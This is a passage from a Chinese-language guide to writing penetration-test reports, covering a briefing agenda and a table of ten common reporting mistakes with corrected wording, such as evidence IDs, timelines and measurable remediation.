| 1:40-2:40 | 三件事与期限 | 「本周签 GPO、14 天换 7 个服务账号、30 天拆 445」 | 修复步骤细节 |
| 2:40-3:40 | 检测缺口 | 「90 分钟里 3 次可被检出的机会，日志都有，规则没写」 | 规则语法 |
| 3:40-4:30 | 数据触碰范围 | 「读 3 行做证明，未导出，已 shred 并留哈希」 | 表结构 |
| 4:30-5:00 | 复测与判定 | 「7 天后复测签名，判定标准是清单 0 行」 | 工具版本 |
跳过的内容统一进「会后材料」：逐条 CVE、扫描器原始输出、全部 Medium/Low、工具清单、时间线明细。会上被追问细节就报编号（`F-03`、`EVID-014`），不背命令。

---
## 七、常见错误（10 条，每条都能让报告报废）

| # | 报废写法 | 为什么废 | 改成 |
|---|---|---|---|
| 1 | 「已完全控制内网」 | 无从复核的绝对判断，一句夸大推翻整份报告 | 「在 dc01 取得域管理员上下文，可读取 3 台域控的 NTDS（EVID-021）」 |
| 2 | 「成功提权」不挂证据号 | 复核环节等于没做 | 每个动作挂 `EVID-0xx`，无编号不写 |
| 3 | 路径只有入口和结果，中间跳过 | 客户看不出阻断点在哪 | 五段骨架每跳一张节点卡 |
| 4 | 「加强口令策略」「完善管理制度」 | 空泛到验收不了 | 动作 + 范围 + 期限 + 验收命令（清单返回 0 行） |
| 5 | 只写成功路径，删掉失败尝试 | 客户误判成本与暴露面 | 失败支路单列一节，写耗时与噪声量 |
| 6 | 时间线用本地时间无偏移，事后回忆补 | 与客户日志对不上，整条线作废 | `mk-timeline.sh` 从证据头部生成，双时区列 |
| 7 | 截图只有终端，无主机名与时间 | 静态图绑不住资产 | 全屏 + 标题带主机名时间，同名 `.log` 交叉引用 |
| 8 | 复现脚本要手工改 5 处才能跑 | 「复现」变成「你再摸索一遍」 | 参数走环境变量、版本进 `env.yaml`、`--dry-run` 可空跑 |
| 9 | 把「推断」写成「已确认」 | 复核不成立，全部结论随之降级 | 动词分档：看到/读取/抽样/导出/控制，各写各的 |
| 10 | 交付物无版本、无哈希、无变更记录 | 客户手里的和你签字的不一致 | 封面元数据 + `version_history` + 文件 `sha256` 写进交付清单 |